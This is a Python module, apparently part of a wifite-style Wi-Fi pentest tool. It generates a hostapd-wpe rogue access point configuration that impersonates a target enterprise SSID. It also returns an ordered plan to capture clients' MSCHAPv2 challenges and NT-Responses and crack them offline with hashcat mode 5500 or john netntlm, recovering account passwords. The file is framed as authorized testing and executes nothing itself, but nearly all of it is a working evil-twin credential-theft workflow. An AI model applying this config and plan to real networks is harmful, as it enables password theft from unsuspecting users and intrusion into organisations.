"""Offline enterprise rogue-AP orchestration for EAP-MSCHAPv2 capture.

In an authorized enterprise (802.1X) pentest, a hostapd-wpe / FreeRADIUS-wpe
rogue AP impersonates the target SSID so a client that is not configured to
validate the server attempts EAP-PEAP/TTLS with inner MSCHAPv2. The rogue
RADIUS logs the Authenticator/Peer challenges and the client's NT-Response,
which :mod:`wifite.util.eap_credentials` converts to crackable hashes for
offline password recovery.

This module performs NO network or process execution. It only produces the
hostapd-wpe configuration text and an ordered capture plan. The actual radio
capture requires hostapd-wpe / FreeRADIUS-wpe plus real hardware and a
victim client and is therefore unverified here; see each plan's
``limitations``.
"""

import argparse
import json
import sys

from wifite.util import eap_credentials


SSID_MAX_BYTES = 32
# 2.4 GHz channels 1..14; 5 GHz 36..196 (UNII range). Anything else is rejected.
_24GHZ = set(range(1, 15))
_5GHZ = set(range(36, 197))


def _validate(ssid, channel, interface):
    if not isinstance(ssid, str) or not ssid:
        raise ValueError("ssid must be a non-empty string")
    if len(ssid.encode("utf-8")) > SSID_MAX_BYTES:
        raise ValueError("ssid must be at most %d bytes" % SSID_MAX_BYTES)
    if isinstance(channel, bool) or not isinstance(channel, int):
        raise ValueError("channel must be an integer")
    if channel not in _24GHZ and channel not in _5GHZ:
        raise ValueError("channel must be a valid 2.4GHz (1-14) or 5GHz (36-196) channel")
    if not isinstance(interface, str) or not interface.strip():
        raise ValueError("interface must be a non-empty string")


def hw_mode_for_channel(channel):
    """hostapd hw_mode for a channel ('g' for 2.4GHz, 'a' for 5GHz)."""
    return "g" if channel <= 14 else "a"


def build_hostapd_config(ssid, channel, interface, *,
                         eap_user_file="hostapd.eap_user",
                         server_cert="server.pem",
                         private_key="server.key",
                         private_key_passwd=None):
    """Return a hostapd-wpe style enterprise rogue-AP configuration string."""
    _validate(ssid, channel, interface)
    ca_cert = "ca.pem"
    lines = [
        "# hostapd-wpe rogue enterprise AP (authorized testing only).",
        "# Generated offline; requires hostapd-wpe / FreeRADIUS-wpe to run.",
        "interface=%s" % interface.strip(),
        "ssid=%s" % ssid,
        "channel=%d" % channel,
        "hw_mode=%s" % hw_mode_for_channel(channel),
        "driver=nl80211",
        "auth_algs=1",
        "ieee8021x=1",
        "eap_server=1",
        "eap_user_file=%s" % eap_user_file,
        "ca_cert=%s" % ca_cert,
        "server_cert=%s" % server_cert,
        "private_key=%s" % private_key,
    ]
    if private_key_passwd is not None:
        lines.append("private_key_passwd=%s" % private_key_passwd)
    lines.extend([
        "wpa=2",
        "wpa_key_mgmt=WPA-EAP",
        "wpa_pairwise=CCMP",
        "rsn_pairwise=CCMP",
    ])
    return "\n".join(lines) + "\n"


def credentials_from_capture(username, authenticator_challenge, peer_challenge,
                             nt_response):
    """Delegate to eap_credentials.build_crackable for captured MSCHAPv2 fields."""
    return eap_credentials.build_crackable(
        username, authenticator_challenge, peer_challenge, nt_response)


def plan_capture(ssid, channel, interface):
    """Return an ordered offline plan for an enterprise EAP-MSCHAPv2 capture."""
    _validate(ssid, channel, interface)
    return {
        "target_ssid": ssid,
        "channel": channel,
        "interface": interface.strip(),
        "steps": [
            "Stand up the rogue AP with the hostapd-wpe config from "
            "build_hostapd_config(ssid, channel, interface) "
            "(requires hostapd-wpe / FreeRADIUS-wpe).",
            "Wait for a client to attempt EAP-PEAP/TTLS with inner MSCHAPv2 "
            "against the impersonated SSID.",
            "Extract the MSCHAPv2 Authenticator Challenge, Peer Challenge, "
            "username, and 24-byte NT-Response from the hostapd-wpe log.",
            "Convert with wifite.util.eap_credentials.build_crackable (via "
            "credentials_from_capture) into hashcat -m 5500 / john NETNTLM "
            "input.",
            "Crack offline with hashcat -m 5500 or john --format=netntlm "
            "against a wordlist to recover the account password.",
        ],
        "output": {
            "converter": "wifite.util.eap_credentials.build_crackable",
            "hashcat_mode": 5500,
            "john_format": "netntlm",
        },
        "limitations": [
            "This module only generates configuration and a plan; it performs "
            "no network or process activity.",
            "Live capture requires hostapd-wpe / FreeRADIUS-wpe, compatible "
            "hardware, and a victim client; it is unverified here.",
            "Only clients that fail to validate the RADIUS server certificate "
            "will disclose MSCHAPv2 material.",
        ],
    }


def main(argv=None):
    parser = argparse.ArgumentParser(
        description="Generate an offline enterprise rogue-AP config or capture "
                    "plan for EAP-MSCHAPv2 (authorized testing; no execution).")
    parser.add_argument("mode", choices=["config", "plan"],
                        help="Emit the hostapd-wpe config or the capture plan.")
    parser.add_argument("--ssid", required=True)
    parser.add_argument("--channel", required=True, type=int)
    parser.add_argument("--interface", required=True)
    args = parser.parse_args(argv)
    try:
        if args.mode == "config":
            sys.stdout.write(
                build_hostapd_config(args.ssid, args.channel, args.interface))
        else:
            json.dump(plan_capture(args.ssid, args.channel, args.interface),
                      sys.stdout, indent=2)
            print()
    except ValueError as error:
        print("eap rogue error: %s" % error, file=sys.stderr)
        return 2
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
